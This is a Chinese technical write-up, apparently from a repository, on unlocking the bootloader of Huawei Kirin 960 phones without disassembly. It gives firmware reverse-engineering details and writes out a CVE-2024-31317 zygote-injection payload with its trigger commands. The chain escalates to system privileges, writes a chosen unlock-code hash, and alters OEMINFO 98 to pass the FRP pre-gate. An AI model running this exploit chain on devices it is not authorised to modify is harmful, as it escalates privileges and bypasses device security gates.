# 原理：麒麟 960（`hi3660`）华为设备免拆机 Bootloader 解锁

[English](PRINCIPLE.en.md) · [首页](../README.md)

本文以 2026-10-26 在 `SHT-AL09`（HarmonyOS 2.0.0.230）上的实测与静态逆向记录为基础脱敏整理，并已于 2026-12 通过社区在 `SHT-W09`（HarmonyOS 2.0）、欧版 `CMR-AL09`（EMUI 9.1.0.343）、欧版 `CMR-W09`（EMUI 9.1.0.381）以及华为 P10 `VTR-AL00`（EMUI 9.1.0.228/231）上的端到端复核；各项验证状态与未覆盖边界见文末第 5 节。

---

## 1. `oem unlock` 的三道关

`fastboot oem unlock <code>` 的调用链（SHT-AL09 HOS 2.0.0.230 的 `FASTBOOT2.bin` 裸镜像基准，地址仅对本版本有效）：

```
0x197b8  命令分类器   strcmp(cmd, "oem unlock") → tail-branch 0x20658
0x20658  FRP 前置门控（先于密码校验执行）
0x2a838  oem unlock 真实 handler（usr_fastboot_unlock）
  ├─ 读 ku+780（USER LockState）：已解锁 → "already fastboot unlocked"
  ├─ bl 0x2c0f8              密码校验
  └─ 通过后：ku+780=1 → 写 misc → 写 oeminfo 93 → wipe_data → 重启
```

### 第 1 关：FRP 前置门控（`0x20658` → `0x203fc`）

`oeminfo_frp_stat_info @0x203fc`：

| OEMINFO 95（Phone finder） | OEMINFO 98 与 `PRF\0` 比较 | 结果 |
|---|---|---|
| 非 0 | 不检查 | 返回 2 → `Necessary to disable Phone finder!` |
| 0 | **不匹配** | 直接 `return 1` → **放行**（不读 frp 分区） |
| 0 | 匹配（`50 52 46 00`） | 去读 `frp` 分区最后 1 字节 |

关键点：

- 常量是 **`PRF\0`**（小端 `50 52 46 00` = `0x00465250`），不是 `FRP\0`。
- `OEMINFO 98` 原来是 `PRF\0` + 508×`00`（512 字节定长块）。把它前 4 字节改成 `FRP\0`、后 508 字节保持原样（前 4 字节不匹配 `PRF\0`）后，门控直接放行。
- 我们无法在 `system_app` 域写 `frp` 分区，所以“让 Block 98 不等于 `PRF\0`”是唯一可执行路径；该修改可逆（写回原 512 字节即可）。
- **`OEMINFO 95` 是账号/查找设备状态，不是锁标志**。本项目只读它做前置校验（必须为 0），不提供任何写 95 的代码；写 95 的 bit0 在实测中也不会改变锁状态。

### 第 2 关：密码校验（`0x2c0f8`）

```
0x2c154  cmp w23, #0x10        输入长度必须 == 16
0x2c17c  memcpy(&req+8, "USRKEY", 7)
0x2c19c  w4 = 315              NVE 索引 315（USRKEY）
0x2c1b8  nvme->read(&req)      读 NVE[315]，32 字节
0x2c1f8  bl 0xed51c            SHA-256(输入)
0x2c208  memcmp(32)
```

校验公式：

```
SHA256(16 字符解锁码) == NVE[315] 的 32 字节
```

华为官方解锁码申请服务已关闭，但 NVE[315] 可以通过 HAL 写入，因此可以写入**自己选的 16 字符码**的 SHA-256。

### 第 3 关：屏幕确认

`oem unlock` 通过密码校验后，屏幕会弹出确认框，手动点“继续”后固件执行解锁、写 misc/oeminfo 93、`wipe_data` 并重启。

---

## 2. 设备端执行链

```
adb shell (shell, uid 2000)
  └─ CVE-2024-31317：settings put global hidden_api_blacklist_exemptions <payload>
       └─ zygote 解析换行协议 → --invoke-with 以 uid 1000 / u:r:system_app:s0 执行命令
            └─ app_process 加载 /data/local/tmp/m5unlock.dex → M5Unlock
                 ├─ HwBinder.getService("...hwfactoryinterface@1.1::IHwFactoryInterface",
                 │                       "hwfactoryinterface_hal")  → 直连，不经 hwservicemanager
                 ├─ IHwBinder.transact(0x38 / 0x3c / 0x3d, HwParcel, ...)
                 └─ 反射 com.huawei.android.os.HwOemInfoCustEx.writeByteArrayToOeminfo
```

### 2.1 CVE-2024-31317 注入

`settings put global hidden_api_blacklist_exemptions` 的值会被 `ActivityManagerService$HiddenApiSettings.update()` 按逗号切分后送入 `ZygoteProcess.maybeSetApiBlacklistExemptions()`；该函数把每个列表项按行写入 zygote 的换行分隔协议，**没有过滤换行**（2024-06 之后才修复）。构造如下值即可注入一条 zygote 启动命令：

```
LClass1;->method1(
9
--setuid=1000
--setgid=1000
--setgroups=3003
--runtime-args
--seinfo=platform
--runtime-flags=1
--nice-name=m5unlock
--invoke-with
<shell 命令> #
```

- 第一行 `LClass1;->method1(` 用于消耗掉前一个 `--set-api-blacklist-exemptions` 参数。
- `--seinfo=platform` 匹配真机 `seapp_contexts` 的 `user=system seinfo=platform`，最终域为 `u:r:system_app:s0`、uid 1000。
- 触发序列（缺一不可）：

```sh
settings delete global hidden_api_blacklist_exemptions
am force-stop com.android.settings
settings put global hidden_api_blacklist_exemptions warm1     # 建立 observer 状态
sleep 1
settings put global hidden_api_blacklist_exemptions "$(cat /data/local/tmp/m5_payload.txt)"
sleep 1
am start -a android.settings.SETTINGS                        # 触发 update()
```

- 注入后 `ZygoteProcess` 连接会 Broken pipe，**每次开机只有一次机会**。脚本用 `boot_id` 强制“一 boot 一注入”。
- 注入残留会导致下次开机每次 fork 都重放载荷（卡开机动画），所以必须删除 `hidden_api_blacklist_exemptions` 并校验为 `null`。

### 2.2 HAL 接口（`hwfactoryinterface@1.1`）

通过 `android.os.HwBinder.getService(iface, "hwfactoryinterface_hal")` 直连（绕开 `system_app` 无 `find IBase` 权限的 hwservicemanager 路径）。事务码：

| code | 方法 | 请求 | 应答 |
|---|---|---|---|
| `0x38` | `oeminfo_Read(int idx, int len)` | `int32 idx, int32 len` | `int32 status, int32 ret, [int32 datalen,] hidl_string data`（随固件版本有差异；本工具优先走二进制安全的 JNI `getByteArrayFromOeminfo`） |
| `0x39` | `oeminfo_write(int idx, int len, string data)` | `int32, int32, string` | `int32 status, int32 ret`（本工具写 98 走 JNI `writeByteArrayToOeminfo`） |
| `0x3b` | `oeminfo_getinfo(int idx)` | `int32 idx` | `int32 status, int32 a, int32 b` |
| `0x3c` | `nv_common_write(int idx, string name, int len, string data)` | 4 个字段 | `int32 status, int32 ret` |
| `0x3d` | `nv_common_read(int idx, string name, int len)` | 3 个字段 | `int32 status, int32 ret, hidl_string data` |

关键坑：

- `0x3d` 的应答有 **`status` 与 `ret` 两个 `int32` 前缀**，必须先读完两个 `int32` 再 `readString()`；同时其 `hidl_string` 承载原始 NVE 字节，**非 UTF-8 时 `readString()` 会抛 `IllegalArgumentException`**（原厂 NVE[315] 通常就是这种二进制摘要）。脚本把这种情况记录为 `UNREADABLE`。
- `0x3c` 的 `data` 也是 `hidl_string`：Java 侧 `writeString()` 只能无损传递合法 Modified UTF-8，因此需要第 2.3 节的 UTF-8 安全码。
- 读写 OEMINFO 95/98 直接优先走 `com.huawei.android.os.HwOemInfoCustEx` 的 JNI 字节数组通道（`getByteArrayFromOeminfo` / `writeByteArrayToOeminfo`），在 C++ 层按显式长度拷贝，不受 `\0` 截断和不同版本 `0x38` 应答头差异影响；修改 OEMINFO 98 时仅将前 4 字节改为 `FRP\0`，保留后 508 字节原样，写完后回读逐字节比对。

### 2.3 为什么写 NVE[315] 需要一个“UTF-8 安全”的解锁码

NVE[315] 存的是 32 字节 SHA-256。Java 侧只能 `writeString(new String(bytes, "UTF-8"))`：

- 若摘要含非法 UTF-8 字节（如 `0xF0+`、孤立 continuation、overlong、代理区、NUL），往返会被破坏（实测早期把摘要写成 `3F`/`?`）。
- 因此搜索一个 16 字符码，使它的 SHA-256 恰好满足：

```
无 0x00；字节范围仅 0x01-0x7F / C2-DF+1cont / E0-EF+2cont；
3 字节排除 overlong（E0 A0 以下）与代理区（ED A0 以上）；排除 F0+
```

概率约为 `P ≈ 2.8e-7`（期望约 357 万次尝试，第三方独立 DP 复核；早期估计 1.29e8 偏悲观 33 倍）。`scripts/gen-code.py` 用随机 8 位十六进制前缀 + 计数器并行搜索，实测 8 进程约 20–80 秒。

写入后回读 32 字节必须与写入值**逐字节相等**；解锁时 `fastboot oem unlock <code>` 才能通过第 2 关。

---

## 3. 最小写入集与顺序

工具只做以下两步持久化写入（顺序：NVE 315 → OEMINFO 98）：

1. `NVE[315] = SHA256(code)`（32 字节，UTF-8 安全），回读校验。
2. `OEMINFO[98]` 前 4 字节改为 `"FRP\0"`（保留后 508 字节原样，共 512 字节），回读校验。
3. `fastboot oem unlock <code>` → 屏幕确认 → 解锁成功。

所有写命令（`write` / `write98` / `write315`）入口都先调用同一个 `requireOeminfo95Zero()`：读取 `OEMINFO 95`，非全零立即 `RESULT=FAIL`；payload 中没有任何写 95 的代码路径。

写入前的强制校验：

- `OEMINFO 95` 必须全零（否则中止，提示退出华为账号/关闭查找设备）。
- `OEMINFO 98` 当前 512 字节的 SHA-256 必须等于备份记录的 SHA-256（否则中止，防止设备状态变化）。
- `NVE[315]` 当前值必须等于备份值；备份为 `UNREADABLE` 时需要显式 `--accept-nve-unrecoverable`。若当前值已经等于目标 SHA-256（上次写到一半失败），允许续写剩余步骤。

---

## 4. 脱敏与边界

- 原实测设备使用的 16 字符解锁码、对应 SHA-256、设备序列号与本地路径均**未**写入本仓库；`scripts/gen-code.py` 每次生成新的随机码，保存在仓库外的本地状态目录。
- 本工具不修改 `OEMINFO 95`、不写 `frp` 分区、不涉及华为账号/激活锁。
- 不包含任何华为专有二进制（HAL `.so`、固件镜像、`UPDATE.APP` 等）。

---

## 5. 验证状态与待确认边界（诚实清单）

1. **已复核（最小两步写入与仅写 `NVE[315]`）**：原 `SHT-AL09` 实测设备曾做过额外试写；2026-12 社区在全新未解锁的 `SHT-W09`（HarmonyOS 2.0）和华为 P10 `VTR-AL00`（EMUI 9.1）上仅执行 `NVE[315]` + `OEMINFO[98]` 两步写入即一次解锁成功；在欧版 `CMR-AL09`（EMUI 9.1.0.343）与欧版 `CMR-W09`（EMUI 9.1.0.381，开启开发者选项 OEM 解锁后 fastboot 原生显示 `FRP Unlock`）上仅写 `NVE[315]` 亦一次解锁成功。现 `apply` 默认按地区与系统属性自动分流（`--oeminfo98 auto`，遇 `FRP Lock` 时由 `unlock` 引导补写 `OEMINFO[98]`）。
2. **已复核（重建代码与三端跨平台流程）**：本仓库重建的 `android/M5Unlock.java`（`prebuilt/m5unlock.dex`）与 `scripts/m5-unlock.py` 已在 **Linux / Windows / macOS** 三大主机平台及 **HarmonyOS 2.0 / EMUI 9.1** 两种底座上完成端到端实测。
3. **未启用路径**：`0x39 oeminfo_write` 的参数含义未完全定死，本工具继续只走已验通的 JNI 字节数组通道（`writeByteArrayToOeminfo`）；若该 JNI 方法在某个固件版本不可用，`apply` 会安全失败（`RESULT=FAIL`）。
4. **未实测边界**：其他麒麟 960 Android 9 机型（如 M5 Pro `CMR-AL19`、Mate 9、海外版 P10 / P10 Plus、荣耀 9、荣耀 V9 等）的 HAL 版本、OEMINFO 布局与分区名可能存在差异，默认仍按未实测机型拦截写入，需先跑只读检测。
